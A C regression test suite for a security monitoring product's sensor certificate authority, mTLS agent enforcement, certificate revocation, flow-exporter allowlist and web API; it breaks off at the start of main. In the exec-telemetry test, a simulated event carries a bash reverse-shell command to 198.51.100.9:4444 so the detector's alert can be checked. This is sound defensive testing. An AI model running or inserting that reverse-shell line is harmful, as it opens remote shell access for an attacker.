/*
 * test_faz3_sensors.c — Comprehensive Regression & Verification Suite for Faz 3
 *
 * Verifies every Faz 3 Zero-Spoof Sensor Network & Enterprise Security upgrade:
 *   1. Persistent Local CA (survives restart with identical CA/server fingerprints),
 *      one-time enrollment tokens (single-use), PEM CSR signing, per-agent mTLS
 *      enforcement, revoked-cert rejection, and rich kernel execve/process-tree/
 *      SHA-256/TX-RX telemetry ingestion into WARDEN.
 *   2. NetFlow/IPFIX/sFlow authorized exporter IPv4+IPv6 CIDR allowlist (drops
 *      unauthorized exporters, accepts IPv4-mapped IPv6 & IPv6 exporters, parses
 *      sFlow v5 IPv6 0x86DD headers & tracks IPv6 hosts).
 *   3. Real 5-tuple flow snapshot (ids_get_flows_snapshot), on-demand Flight
 *      Recorder dump (flight_rec_dump_ondemand), and end-to-end remote Probe
 *      PCAP pull (probe_client_request_pcap -> evidence/*.pcap).
 *   4. Live HTTPS Web API endpoints (/api/sensors/pki, /pki/token, /pki/enroll,
 *      /pki/revoke, /agents/events, /flows/allowlist).
 */
#include "agent_server.h"
#include "app_config.h"
#include "behavior.h"
#include "flight_rec.h"
#include "flow_collector.h"
#include "platform.h"
#include "probe_client.h"
#include "sensor_ca.h"
#include "storage.h"
#include "warden.h"
#include "web_auth.h"
#include "web_server.h"

#include <arpa/inet.h>
#include <assert.h>
#include <netinet/in.h>
#include <pthread.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/un.h>
#include <time.h>
#include <unistd.h>

#ifdef HAVE_OPENSSL
#include <openssl/bio.h>
#include <openssl/evp.h>
#include <openssl/pem.h>
#include <openssl/ssl.h>
#include <openssl/x509.h>
#endif

static int has_alert_sig(const char *substr) {
    static IdsGuiAlert arr[IDS_MAX_GUI_ALERTS];
    int n = ids_get_alerts_snapshot(arr, IDS_MAX_GUI_ALERTS);
    for (int i = 0; i < n; i++) {
        if (strstr(arr[i].sig_name, substr) != NULL) return 1;
    }
    return 0;
}

#ifdef HAVE_OPENSSL
static int write_text_file(const char *path, const char *txt) {
    FILE *f = fopen(path, "w");
    if (!f) return -1;
    fputs(txt, f);
    fclose(f);
    chmod(path, 0600);
    return 0;
}

static int https_req(int port, const char *method, const char *path,
                     const char *cookie, const char *csrf, const char *body,
                     int *status_out, char *resp_out, size_t resp_sz) {
    if (status_out) *status_out = 0;
    if (resp_out && resp_sz) resp_out[0] = '\0';
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) return -1;
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_port = htons((uint16_t)port);
    inet_pton(AF_INET, "127.0.0.1", &sa.sin_addr);
    if (connect(fd, (struct sockaddr *)&sa, sizeof(sa)) != 0) { close(fd); return -1; }

    SSL_CTX *ctx = SSL_CTX_new(TLS_client_method());
    SSL *ssl = SSL_new(ctx);
    SSL_set_fd(ssl, fd);
    if (SSL_connect(ssl) != 1) { SSL_free(ssl); SSL_CTX_free(ctx); close(fd); return -1; }

    char req[8192];
    size_t blen = body ? strlen(body) : 0;
    int n = snprintf(req, sizeof(req),
                     "%s %s HTTP/1.1\r\n"
                     "Host: 127.0.0.1:%d\r\n"
                     "Connection: close\r\n"
                     "%s%s%s"
                     "%s%s%s"
                     "Content-Type: application/json\r\n"
                     "Content-Length: %zu\r\n\r\n%s",
                     method, path, port,
                     cookie && cookie[0] ? "Cookie: ashwire_sid=" : "",
                     cookie && cookie[0] ? cookie : "",
                     cookie && cookie[0] ? "\r\n" : "",
                     csrf && csrf[0] ? "X-Ashwire-CSRF: " : "",
                     csrf && csrf[0] ? csrf : "",
                     csrf && csrf[0] ? "\r\n" : "",
                     blen, body ? body : "");
    SSL_write(ssl, req, n);

    char raw[32768];
    size_t got = 0;
    int r;
    while (got + 1 < sizeof(raw) &&
           (r = SSL_read(ssl, raw + got, (int)(sizeof(raw) - 1 - got))) > 0)
        got += (size_t)r;
    raw[got] = '\0';
    SSL_shutdown(ssl);
    SSL_free(ssl);
    SSL_CTX_free(ctx);
    close(fd);

    int sc = 0;
    sscanf(raw, "HTTP/%*s %d", &sc);
    if (status_out) *status_out = sc;
    const char *sep = strstr(raw, "\r\n\r\n");
    if (sep && resp_out && resp_sz) snprintf(resp_out, resp_sz, "%s", sep + 4);
    return 0;
}

static int ssl_readline(SSL *ssl, char *out, size_t sz) {
    size_t len = 0;
    while (len + 1 < sz) {
        char ch;
        int n = SSL_read(ssl, &ch, 1);
        if (n <= 0) return -1;
        if (ch == '\n') { out[len] = '\0'; return (int)len; }
        if (ch != '\r') out[len++] = ch;
    }
    out[len] = '\0';
    return (int)len;
}

/* ==================================================================
 *  1. Persistent Local CA, CSR Signing, mTLS Enforcement & Exec Telemetry
 * ================================================================== */
static void test_local_ca_mtls_and_exec(const char *tmpdir) {
    printf("  [1] Persistent Local CA, CSR Signing, mTLS Enforcement & Rich Exec Telemetry...\n");
    assert(sensor_ca_init() == 0);
    SensorCaInfo ci1;
    sensor_ca_get_info(&ci1);
    assert(ci1.ready == 1);
    assert(strlen(ci1.ca_fp) == 64);
    assert(strlen(ci1.server_fp) == 64);

    /* Persistence check: reload must keep exact same CA & server fingerprints */
    sensor_ca_cleanup();
    assert(sensor_ca_init() == 0);
    SensorCaInfo ci2;
    sensor_ca_get_info(&ci2);
    assert(strcmp(ci1.ca_fp, ci2.ca_fp) == 0);
    assert(strcmp(ci1.server_fp, ci2.server_fp) == 0);

    /* One-time enrollment token: usable strictly ONCE */
    char etok[65] = "", lbl[64] = "";
    assert(sensor_ca_create_enroll_token("csr-host", 600, etok, sizeof(etok)) == 0);
    assert(sensor_ca_consume_enroll_token(etok, lbl, sizeof(lbl)) == 0);
    assert(strcmp(lbl, "csr-host") == 0);
    assert(sensor_ca_consume_enroll_token(etok, lbl, sizeof(lbl)) != 0);

    /* CSR signing test */
    EVP_PKEY_CTX *kctx = EVP_PKEY_CTX_new_id(EVP_PKEY_RSA, NULL);
    EVP_PKEY *rkey = NULL;
    assert(kctx && EVP_PKEY_keygen_init(kctx) > 0 &&
           EVP_PKEY_CTX_set_rsa_keygen_bits(kctx, 2048) > 0 &&
           EVP_PKEY_keygen(kctx, &rkey) > 0);
    EVP_PKEY_CTX_free(kctx);
    X509_REQ *req = X509_REQ_new();
    X509_REQ_set_version(req, 0);
    X509_NAME_add_entry_by_txt(X509_REQ_get_subject_name(req), "CN", MBSTRING_ASC,
                               (const unsigned char *)"csr-agent-01", -1, -1, 0);
    X509_REQ_set_pubkey(req, rkey);
    assert(X509_REQ_sign(req, rkey, EVP_sha256()) > 0);
    BIO *rbio = BIO_new(BIO_s_mem());
    assert(PEM_write_bio_X509_REQ(rbio, req) == 1);
    char *rdata = NULL;
    long rlen = BIO_get_mem_data(rbio, &rdata);
    char csr_pem[4096];
    assert(rlen > 0 && (size_t)rlen < sizeof(csr_pem));
    memcpy(csr_pem, rdata, (size_t)rlen);
    csr_pem[rlen] = '\0';
    BIO_free(rbio); X509_REQ_free(req); EVP_PKEY_free(rkey);

    char signed_cert[8192] = "", ca_pem[8192] = "", csr_serial[40] = "";
    assert(sensor_ca_sign_csr("csr-agent-01", csr_pem, signed_cert, sizeof(signed_cert),
                              ca_pem, sizeof(ca_pem), csr_serial, sizeof(csr_serial)) == 0);
    assert(strstr(signed_cert, "BEGIN CERTIFICATE") != NULL);
    assert(strlen(csr_serial) >= 16);

    /* Issue complete mTLS client cert + key for live agent_server mTLS test */
    char cli_cert[8192] = "", cli_key[8192] = "", cli_serial[40] = "";
    assert(sensor_ca_issue_client_cert("mtls-node-01", cli_cert, sizeof(cli_cert),
                                       cli_key, sizeof(cli_key), ca_pem, sizeof(ca_pem),
                                       cli_serial, sizeof(cli_serial)) == 0);
    char cpath[256], kpath[256], capath[256];
    snprintf(cpath,  sizeof(cpath),  "%s/cli.crt", tmpdir);
    snprintf(kpath,  sizeof(kpath),  "%s/cli.key", tmpdir);
    snprintf(capath, sizeof(capath), "%s/ca.crt",  tmpdir);
    assert(write_text_file(cpath, cli_cert) == 0);
    assert(write_text_file(kpath, cli_key) == 0);
    assert(write_text_file(capath, ca_pem) == 0);

    int aport = 19610 + (getpid() % 200);
    agent_server_init();
    sensor_ca_set_mtls_required(1);
    assert(agent_server_start("127.0.0.1", aport, "faz3-secret-token") == 0);
    platform_sleep_ms(100);

    /* 1a. Client WITHOUT mTLS cert MUST be rejected when mtls_required=1 */
    {
        int fd = socket(AF_INET, SOCK_STREAM, 0);
        struct sockaddr_in sa;
        memset(&sa, 0, sizeof(sa));
        sa.sin_family = AF_INET; sa.sin_port = htons((uint16_t)aport);
        inet_pton(AF_INET, "127.0.0.1", &sa.sin_addr);
        assert(connect(fd, (struct sockaddr *)&sa, sizeof(sa)) == 0);
        SSL_CTX *ctx = SSL_CTX_new(TLS_client_method());
        SSL *ssl = SSL_new(ctx);
        SSL_set_fd(ssl, fd);
        assert(SSL_connect(ssl) == 1);
        char line[512] = "";
        assert(ssl_readline(ssl, line, sizeof(line)) > 0);
        assert(strstr(line, "mtls_required") != NULL);
        SSL_shutdown(ssl); SSL_free(ssl); SSL_CTX_free(ctx); close(fd);
    }

    /* 1b. Client WITH valid CA-signed mTLS cert connects, authenticates WITHOUT needing HMAC,
     *     and streams rich execve + conn (TX/RX bytes) telemetry! */
    ids_purge_alerts();
    {
        int fd = socket(AF_INET, SOCK_STREAM, 0);
        struct sockaddr_in sa;
        memset(&sa, 0, sizeof(sa));
        sa.sin_family = AF_INET; sa.sin_port = htons((uint16_t)aport);
        inet_pton(AF_INET, "127.0.0.1", &sa.sin_addr);
        assert(connect(fd, (struct sockaddr *)&sa, sizeof(sa)) == 0);
        SSL_CTX *ctx = SSL_CTX_new(TLS_client_method());
        assert(SSL_CTX_use_certificate_file(ctx, cpath, SSL_FILETYPE_PEM) == 1);
        assert(SSL_CTX_use_PrivateKey_file(ctx, kpath, SSL_FILETYPE_PEM) == 1);
        assert(SSL_CTX_load_verify_locations(ctx, capath, NULL) == 1);
        SSL_CTX_set_verify(ctx, SSL_VERIFY_PEER, NULL);
        SSL *ssl = SSL_new(ctx);
        SSL_set_fd(ssl, fd);
        assert(SSL_connect(ssl) == 1);

        char line[512] = "";
        assert(ssl_readline(ssl, line, sizeof(line)) > 0 && strstr(line, "\"challenge\"") != NULL);
        const char *auth =
            "{\"type\":\"auth\",\"hmac\":\"\",\"host\":\"mtls-node-01\",\"os\":\"linux\","
            "\"ip\":\"10.70.0.10\",\"mac\":\"AA:BB:CC:11:22:33\",\"mode\":\"kernel+sock_diag\"}\n";
        assert(SSL_write(ssl, auth, (int)strlen(auth)) > 0);
        assert(ssl_readline(ssl, line, sizeof(line)) > 0 && strstr(line, "\"mtls\":1") != NULL);

        /* Stream suspicious web->shell exec event with full cmdline, ppid/pproc, sha256 */
        const char *exec_ev =
            "{\"type\":\"exec\",\"pid\":555,\"ppid\":100,\"proc\":\"bash\",\"pproc\":\"nginx\","
            "\"user\":\"www-data\",\"exe\":\"/usr/bin/bash\","
            "\"cmdline\":\"bash -i >& /dev/tcp/198.51.100.9/4444 0>&1\","
            "\"sha256\":\"deadbeef0123456789abcdef0123456789abcdef0123456789abcdef01234567\"}\n";
        assert(SSL_write(ssl, exec_ev, (int)strlen(exec_ev)) > 0);

        /* Stream conn event with real kernel TX/RX byte/packet counters */
        const char *conn_ev =
            "{\"type\":\"conn\",\"src\":\"10.70.0.10\",\"sport\":49100,\"dst\":\"198.51.100.9\","
            "\"dport\":4444,\"proto\":6,\"state\":\"ESTAB\",\"proc\":\"bash\",\"pproc\":\"nginx\","
            "\"pid\":555,\"ppid\":100,\"user\":\"www-data\",\"exe\":\"/usr/bin/bash\","
            "\"tx_bytes\":8192,\"rx_bytes\":16384,\"tx_pkts\":12,\"rx_pkts\":18}\n";
        assert(SSL_write(ssl, conn_ev, (int)strlen(conn_ev)) > 0);

        platform_sleep_ms(120);
        SSL_shutdown(ssl); SSL_free(ssl); SSL_CTX_free(ctx); close(fd);
    }

    AgentHostInfo ags[8];
    int an = agent_server_get_agents(ags, 8);
    assert(an >= 1);
    assert(ags[0].mtls_verified == 1);
    assert(strcmp(ags[0].cert_serial, cli_serial) == 0);
    assert(strcmp(ags[0].telemetry_mode, "kernel+sock_diag") == 0);
    assert(ags[0].tx_bytes == 8192 && ags[0].rx_bytes == 16384);

    AgentExecEvent evs[8];
    int en = agent_server_get_exec_events(evs, 8);
    assert(en >= 1);
    assert(evs[0].suspicious == 1);
    assert(evs[0].ppid == 100 && strcmp(evs[0].pproc, "nginx") == 0);
    assert(strstr(evs[0].sha256, "deadbeef") != NULL);
    assert(has_alert_sig("Suspicious Process Tree"));

    /* 1c. Live revocation kick: keep an mTLS session open, revoke its cert, verify instant disconnect */
    {
        int fd = socket(AF_INET, SOCK_STREAM, 0);
        struct sockaddr_in sa;
        memset(&sa, 0, sizeof(sa));
        sa.sin_family = AF_INET; sa.sin_port = htons((uint16_t)aport);
        inet_pton(AF_INET, "127.0.0.1", &sa.sin_addr);
        assert(connect(fd, (struct sockaddr *)&sa, sizeof(sa)) == 0);
        SSL_CTX *ctx = SSL_CTX_new(TLS_client_method());
        assert(SSL_CTX_use_certificate_file(ctx, cpath, SSL_FILETYPE_PEM) == 1);
        assert(SSL_CTX_use_PrivateKey_file(ctx, kpath, SSL_FILETYPE_PEM) == 1);
        SSL *ssl = SSL_new(ctx);
        SSL_set_fd(ssl, fd);
        assert(SSL_connect(ssl) == 1);
        char line[512] = "";
        assert(ssl_readline(ssl, line, sizeof(line)) > 0); /* challenge */
        const char *auth = "{\"type\":\"auth\",\"hmac\":\"\",\"host\":\"live-kick\",\"os\":\"linux\",\"ip\":\"10.88.0.55\"}\n";
        assert(SSL_write(ssl, auth, (int)strlen(auth)) > 0);
        assert(ssl_readline(ssl, line, sizeof(line)) > 0 && strstr(line, "auth_ok") != NULL);
        platform_sleep_ms(60);

        /* Revoke while connected -> MUST kick active session immediately */
        assert(sensor_ca_revoke(cli_serial, "stolen laptop") == 0);
        assert(sensor_ca_is_revoked(cli_serial) == 1);
        assert(agent_server_disconnect_revoked() >= 1);
        platform_sleep_ms(80);
        /* Subsequent read MUST fail or return cert_revoked */
        int r = ssl_readline(ssl, line, sizeof(line));
        assert(r <= 0 || strstr(line, "cert_revoked") != NULL);
        SSL_shutdown(ssl); SSL_free(ssl); SSL_CTX_free(ctx); close(fd);
    }

    /* Reconnect with revoked cert MUST ALSO be rejected ("cert_revoked") */
    {
        int fd = socket(AF_INET, SOCK_STREAM, 0);
        struct sockaddr_in sa;
        memset(&sa, 0, sizeof(sa));
        sa.sin_family = AF_INET; sa.sin_port = htons((uint16_t)aport);
        inet_pton(AF_INET, "127.0.0.1", &sa.sin_addr);
        assert(connect(fd, (struct sockaddr *)&sa, sizeof(sa)) == 0);
        SSL_CTX *ctx = SSL_CTX_new(TLS_client_method());
        assert(SSL_CTX_use_certificate_file(ctx, cpath, SSL_FILETYPE_PEM) == 1);
        assert(SSL_CTX_use_PrivateKey_file(ctx, kpath, SSL_FILETYPE_PEM) == 1);
        SSL *ssl = SSL_new(ctx);
        SSL_set_fd(ssl, fd);
        assert(SSL_connect(ssl) == 1);
        char line[512] = "";
        assert(ssl_readline(ssl, line, sizeof(line)) > 0);
        assert(strstr(line, "cert_revoked") != NULL);
        SSL_shutdown(ssl); SSL_free(ssl); SSL_CTX_free(ctx); close(fd);
    }

    sensor_ca_set_mtls_required(0);
    agent_server_stop();
}
#endif

/* ==================================================================
 *  2. NetFlow/IPFIX/sFlow Exporter Allowlist + Full IPv6 Support
 * ================================================================== */
static void put16(uint8_t *p, uint16_t v) { p[0] = (uint8_t)(v >> 8); p[1] = (uint8_t)(v & 0xFF); }
static void put32(uint8_t *p, uint32_t v) {
    p[0] = (uint8_t)(v >> 24); p[1] = (uint8_t)(v >> 16);
    p[2] = (uint8_t)(v >> 8);  p[3] = (uint8_t)(v & 0xFF);
}

static void test_flow_allowlist_and_ipv6(void) {
    printf("  [2] NetFlow/IPFIX/sFlow Exporter Allowlist & Full IPv6...\n");
    flow_collector_init();
    flow_collector_allowlist_clear();

    assert(flow_collector_allowlist_add("10.77.0.1") == 0);
    assert(flow_collector_allowlist_add("fd00:10::/64") == 0);
    assert(flow_collector_allowlist_add("not-an-ip") != 0);

    /* Minimal valid NetFlow v5 datagram (24B header + 48B record = 72B) */
    uint8_t nf5[72];
    memset(nf5, 0, sizeof(nf5));
    put16(nf5 + 0, 5); put16(nf5 + 2, 1);
    struct in_addr a4;
    inet_pton(AF_INET, "10.77.0.50", &a4); memcpy(nf5 + 24, &a4, 4);
    inet_pton(AF_INET, "198.51.100.40", &a4); memcpy(nf5 + 28, &a4, 4);
    put32(nf5 + 40, 10); put32(nf5 + 44, 4096);
    put16(nf5 + 56, 51234); put16(nf5 + 58, 443);
    nf5[62] = 6;

    /* Unauthorized exporter MUST be dropped */
    assert(flow_collector_ingest_datagram(0, "10.99.99.99", nf5, sizeof(nf5)) == 0);
    FlowCollectorStats st;
    flow_collector_get_stats(&st);
    assert(st.dropped_unauthorized == 1);
    assert(st.flows_v5 == 0);

    /* Authorized exporter via IPv4-mapped IPv6 MUST be accepted */
    assert(flow_collector_ingest_datagram(0, "::ffff:10.77.0.1", nf5, sizeof(nf5)) == 1);
    flow_collector_get_stats(&st);
    assert(st.flows_v5 == 1);

    /* sFlow v5 datagram with raw Ethernet + IPv6 (0x86DD) TCP header from authorized IPv6 exporter */
    uint8_t eth6[14 + 40 + 20];
    memset(eth6, 0, sizeof(eth6));
    put16(eth6 + 12, 0x86DD);
    eth6[14] = 0x60;
    eth6[14 + 6] = 6; /* TCP */
    struct in6_addr v6s, v6d;
    inet_pton(AF_INET6, "fd00:10::42", &v6s);
    inet_pton(AF_INET6, "2001:db8:99::80", &v6d);
    memcpy(eth6 + 14 + 8,  &v6s, 16);
    memcpy(eth6 + 14 + 24, &v6d, 16);
    put16(eth6 + 54, 52000);
    put16(eth6 + 56, 443);

    uint8_t sf[256];
    memset(sf, 0, sizeof(sf));
    size_t o = 0;
    put32(sf + o, 5); o += 4;   /* sFlow v5 */
    put32(sf + o, 2); o += 4;   /* IPv6 agent addr */
    memcpy(sf + o, &v6s, 16); o += 16;
    o += 12;                    /* sub_agent_id, seq, uptime */
    put32(sf + o, 1); o += 4;   /* 1 sample */
    uint32_t rec_len = 16 + (uint32_t)sizeof(eth6);
    uint32_t samp_len = 32 + 8 + rec_len;
    put32(sf + o, 1); o += 4;        /* standard flow sample */
    put32(sf + o, samp_len); o += 4;
    put32(sf + o + 8, 1);            /* sampling rate = 1 */
    put32(sf + o + 28, 1);           /* num_recs = 1 */
    o += 32;
    put32(sf + o, 1); o += 4;        /* raw packet header */
    put32(sf + o, rec_len); o += 4;
    put32(sf + o + 0, 1);            /* header_proto = Ethernet */
    put32(sf + o + 4, (uint32_t)sizeof(eth6));
    put32(sf + o + 12, (uint32_t)sizeof(eth6));
    o += 16;
    memcpy(sf + o, eth6, sizeof(eth6)); o += sizeof(eth6);

    assert(flow_collector_ingest_datagram(1, "fd00:10::1", sf, o) == 1);
    flow_collector_get_stats(&st);
    assert(st.flows_sflow == 1);
    assert(st.flows_ipv6 >= 1);
    assert(flow_collector_has_host("fd00:10::42") == 1);
}

/* ==================================================================
 *  3. Real 5-Tuple Flow Snapshot + On-Demand Flight Recorder & Remote Probe PCAP Pull
 * ================================================================== */
typedef struct {
    int  lfd;
    char sock_path[128];
    char b64_pcap[2048];
    int  raw_len;
} MockProbeArg;

static size_t test_b64(const uint8_t *in, size_t len, char *out) {
    static const char tbl[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    size_t o = 0;
    for (size_t i = 0; i < len; i += 3) {
        uint32_t v = ((uint32_t)in[i] << 16);
        if (i + 1 < len) v |= ((uint32_t)in[i + 1] << 8);
        if (i + 2 < len) v |= (uint32_t)in[i + 2];
        out[o++] = tbl[(v >> 18) & 0x3Fu];
        out[o++] = tbl[(v >> 12) & 0x3Fu];
        out[o++] = (i + 1 < len) ? tbl[(v >> 6) & 0x3Fu] : '=';
        out[o++] = (i + 2 < len) ? tbl[v & 0x3Fu] : '=';
    }
    out[o] = '\0';
    return o;
}

static void *mock_probe_srv(void *arg) {
    MockProbeArg *ma = (MockProbeArg *)arg;
    int cfd = accept(ma->lfd, NULL, NULL);
    if (cfd < 0) return NULL;
    const char *st = "{\"type\":\"status\",\"sensor\":\"mock-probe\",\"packets\":42,\"alerts\":1,\"flows\":3,\"hosts\":2}\n";
    ssize_t wr = send(cfd, st, strlen(st), 0);
    (void)wr;

    /* Read pcap_pull command */
    char cmd[512] = "";
    size_t clen = 0;
    char ch;
    while (clen + 1 < sizeof(cmd) && recv(cfd, &ch, 1, 0) == 1) {
        if (ch == '\n') break;
        cmd[clen++] = ch;
    }
    cmd[clen] = '\0';
    char req_id[64] = "";
    const char *rp = strstr(cmd, "\"req_id\":\"");
    if (rp) {
        rp += 10;
        size_t i = 0;
        while (rp[i] && rp[i] != '"' && i + 1 < sizeof(req_id)) { req_id[i] = rp[i]; i++; }
        req_id[i] = '\0';
    }
    char resp[3072];
    snprintf(resp, sizeof(resp),
             "{\"type\":\"pcap_data\",\"req_id\":\"%s\",\"packets\":1,\"bytes\":%d,\"b64\":\"%s\"}\n",
             req_id, ma->raw_len, ma->b64_pcap);
    wr = send(cfd, resp, strlen(resp), 0);
    (void)wr;
    platform_sleep_ms(300);
    close(cfd);
    return NULL;
}

static void test_flight_rec_and_remote_pcap_pull(const char *tmpdir) {
    printf("  [3] Real 5-Tuple Flow Snapshot, On-Demand Flight Recorder & Remote Probe PCAP Pull...\n");
    ids_demo_seed_flow("10.88.0.5", "198.51.100.88", 54321, 443, 6, 25, 32768);
    IdsFlowSnapshot fsn[32];
    int fn = ids_get_flows_snapshot(fsn, 32);
    int found_5t = 0;
    for (int i = 0; i < fn; i++) {
        if (strcmp(fsn[i].src_ip, "10.88.0.5") == 0 && fsn[i].src_port == 54321 &&
            fsn[i].dst_port == 443 && fsn[i].proto == 6 && fsn[i].byte_count == 32768)
            found_5t = 1;
    }
    assert(found_5t == 1);

    /* Also verify historical --replay frame timestamp (e.g. 2 hours old) dumps cleanly */
    flight_rec_init();
    uint8_t frame[54];
    memset(frame, 0, sizeof(frame));
    put16(frame + 12, 0x0800);
    frame[14] = 0x45; frame[16] = 0; frame[17] = 40; frame[22] = 64; frame[23] = 6;
    struct in_addr a4;
    inet_pton(AF_INET, "10.88.0.5", &a4);     memcpy(frame + 26, &a4, 4);
    inet_pton(AF_INET, "198.51.100.88", &a4); memcpy(frame + 30, &a4, 4);
    put16(frame + 34, 54321); put16(frame + 36, 443);
    frame[46] = 0x50; frame[47] = 0x02;
    flight_rec_push(frame, (int)sizeof(frame), (int)sizeof(frame), (double)(time(NULL) - 7200), 1);

    char hist_pcap[256];
    snprintf(hist_pcap, sizeof(hist_pcap), "%s/historical.pcap", tmpdir);
    uint32_t hist_pkts = 0;
    assert(flight_rec_dump_ondemand("10.88.0.5", 30, hist_pcap, &hist_pkts) == 0);
    assert(hist_pkts == 1);
    unlink(hist_pcap);

    flight_rec_push(frame, (int)sizeof(frame), (int)sizeof(frame), (double)time(NULL), 1);

    char od_pcap[256];
    snprintf(od_pcap, sizeof(od_pcap), "%s/ondemand.pcap", tmpdir);
    uint32_t pkts = 0;
    assert(flight_rec_dump_ondemand("10.88.0.5", 60, od_pcap, &pkts) == 0);
    assert(pkts == 1);

    /* Read dumped PCAP bytes and serve them via mock probe Unix socket */
    FILE *rf = fopen(od_pcap, "rb");
    assert(rf != NULL);
    uint8_t pbytes[1024];
    size_t plen = fread(pbytes, 1, sizeof(pbytes), rf);
    fclose(rf);
    assert(plen > 24);

    MockProbeArg ma;
    memset(&ma, 0, sizeof(ma));
    snprintf(ma.sock_path, sizeof(ma.sock_path), "%s/mock_probe.sock", tmpdir);
    ma.raw_len = (int)plen;
    test_b64(pbytes, plen, ma.b64_pcap);

    ma.lfd = socket(AF_UNIX, SOCK_STREAM, 0);
    assert(ma.lfd >= 0);
    struct sockaddr_un su;
    memset(&su, 0, sizeof(su));
    su.sun_family = AF_UNIX;
    snprintf(su.sun_path, sizeof(su.sun_path), "%s", ma.sock_path);
    unlink(ma.sock_path);
    assert(bind(ma.lfd, (struct sockaddr *)&su, sizeof(su)) == 0);
    assert(listen(ma.lfd, 2) == 0);

    pthread_t pth;
    assert(pthread_create(&pth, NULL, mock_probe_srv, &ma) == 0);

    probe_client_init();
    int sid = probe_client_add_sensor("mock-probe", 0, ma.sock_path, 0, "", "");
    assert(sid >= 0);
    /* Wait for connected state */
    int connected = 0;
    for (int w = 0; w < 30; w++) {
        ProbeSensorInfo ps[4];
        int pn = probe_client_get_sensors(ps, 4);
        if (pn > 0 && ps[0].connected) { connected = 1; break; }
        platform_sleep_ms(50);
    }
    assert(connected == 1);

    char pulled_path[512] = "";
    uint32_t ppkts = 0;
    uint64_t pbsz = 0;
    assert(probe_client_request_pcap(sid, "10.88.0.5", 30, pulled_path, sizeof(pulled_path), &ppkts, &pbsz) == 0);
    assert(ppkts == 1 && pbsz == plen);
    struct stat pst;
    assert(stat(pulled_path, &pst) == 0 && (size_t)pst.st_size == plen);

    probe_client_cleanup();
    pthread_join(pth, NULL);
    close(ma.lfd);
    unlink(ma.sock_path);
    flight_rec_cleanup();
}

/* ==================================================================
 *  4. Live HTTPS Web API Endpoints for Faz 3
 * ================================================================== */
static void test_faz3_web_api(void) {
    printf("  [4] Live HTTPS API (/pki, /pki/token, /pki/enroll, /pki/revoke, /agents/events, /flows/allowlist)...\n");
    char err[128] = "";
    assert(web_auth_create_user("f3admin", "AdminPass#12345", "admin", err, sizeof(err)) == 0);
    StorageWebSession s_ad;
    int retry = 0;
    assert(web_auth_login("f3admin", "AdminPass#12345", "127.0.0.1", &s_ad, &retry) == 0);

#ifdef HAVE_OPENSSL
    int port = 19910 + (getpid() % 200);
    WebServerConfig wcfg;
    web_server_default_config(&wcfg);
    snprintf(wcfg.bind_addr, sizeof(wcfg.bind_addr), "127.0.0.1");
    wcfg.https_port = port;
    snprintf(wcfg.lan_ip, sizeof(wcfg.lan_ip), "10.70.0.1");
    assert(web_server_start(&wcfg) == 0);
    platform_sleep_ms(120);

    int st = 0;
    char body[24576];

    /* 4a. GET /api/sensors/pki & unauthenticated GET /api/sensors/pki/ca.crt */
    assert(https_req(port, "GET", "/api/sensors/pki", s_ad.sid, NULL, NULL, &st, body, sizeof(body)) == 0);
    assert(st == 200 && strstr(body, "\"ca_fp\"") != NULL && strstr(body, "\"certs\":[") != NULL);
    assert(https_req(port, "GET", "/api/sensors/pki/ca.crt", NULL, NULL, NULL, &st, body, sizeof(body)) == 0);
    assert(st == 200 && strstr(body, "BEGIN CERTIFICATE") != NULL);

    /* 4b. Unauthenticated enroll WITHOUT token MUST fail (401) */
    assert(https_req(port, "POST", "/api/sensors/pki/enroll", NULL, NULL,
                     "{\"cn\":\"rogue-node\"}", &st, body, sizeof(body)) == 0);
    assert(st == 401);

    /* POST /api/sensors/pki/token -> mint one-time token & self-enroll WITHOUT admin session cookie */
    assert(https_req(port, "POST", "/api/sensors/pki/token", s_ad.sid, s_ad.csrf_token,
                     "{\"label\":\"web-enrolled-node\",\"ttl_sec\":600}", &st, body, sizeof(body)) == 0);
    assert(st == 200);
    const char *tp = strstr(body, "\"token\":\"");
    assert(tp != NULL);
    char etok[65] = "";
    tp += 9;
    size_t ti = 0;
    while (tp[ti] && tp[ti] != '"' && ti + 1 < sizeof(etok)) { etok[ti] = tp[ti]; ti++; }
    etok[ti] = '\0';
    assert(strlen(etok) == 32);

    char eb[256];
    snprintf(eb, sizeof(eb), "{\"enroll_token\":\"%s\"}", etok);
    assert(https_req(port, "POST", "/api/sensors/pki/enroll", NULL, NULL,
                     eb, &st, body, sizeof(body)) == 0);
    assert(st == 200 && strstr(body, "BEGIN CERTIFICATE") != NULL && strstr(body, "web-enrolled-node") != NULL);

    /* Reusing same one-time token MUST fail (401 unauthenticated / 403 authenticated) */
    assert(https_req(port, "POST", "/api/sensors/pki/enroll", NULL, NULL,
                     eb, &st, body, sizeof(body)) == 0);
    assert(st == 401);
    assert(https_req(port, "POST", "/api/sensors/pki/enroll", s_ad.sid, s_ad.csrf_token,
                     eb, &st, body, sizeof(body)) == 0);
    assert(st == 403);

    /* 4c. POST /api/sensors/pki/revoke */
    assert(https_req(port, "POST", "/api/sensors/pki/revoke", s_ad.sid, s_ad.csrf_token,
                     "{\"target\":\"web-enrolled-node\",\"reason\":\"decommissioned\"}", &st, body, sizeof(body)) == 0);
    assert(st == 200);

    /* 4d. GET /api/sensors/agents/events */
    assert(https_req(port, "GET", "/api/sensors/agents/events", s_ad.sid, NULL, NULL, &st, body, sizeof(body)) == 0);
    assert(st == 200 && strstr(body, "deadbeef") != NULL && strstr(body, "\"pproc\":\"nginx\"") != NULL);

    /* 4e. Flow exporter allowlist POST / GET / DELETE */
    assert(https_req(port, "POST", "/api/sensors/flows/allowlist", s_ad.sid, s_ad.csrf_token,
                     "{\"entry\":\"192.168.55.1\"}", &st, body, sizeof(body)) == 0);
    assert(st == 200);
    assert(https_req(port, "GET", "/api/sensors/flows", s_ad.sid, NULL, NULL, &st, body, sizeof(body)) == 0);
    assert(st == 200 && strstr(body, "192.168.55.1") != NULL && strstr(body, "\"dropped_unauthorized\"") != NULL);
    assert(https_req(port, "DELETE", "/api/sensors/flows/allowlist?entry=192.168.55.1",
                     s_ad.sid, s_ad.csrf_token, NULL, &st, body, sizeof(body)) == 0);
    assert(st == 200);

    web_server_stop();
#endif
}

int main(void) {
